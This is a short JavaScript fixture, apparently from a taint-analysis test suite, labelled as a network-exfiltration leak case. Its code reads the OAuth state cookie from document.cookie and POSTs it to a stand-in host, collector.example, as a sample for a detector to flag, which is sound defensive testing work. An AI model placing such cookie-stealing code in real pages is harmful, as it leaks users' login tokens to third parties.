// Taint fixture 20: cookie-read source — LEAK (network-exfiltration,
// PARTIALLY_RESOLVED). The OAuth state/nonce cookie (cf. Zoom
// _zm_o2state) is read and POSTed to a third-party host.
const cookies = document.cookie;
const m = cookies.match(/state=([^;]+)/);
const state = m && m[1];
fetch('https://collector.example/collect', { method: 'POST', body: JSON.stringify({ state: state }) });
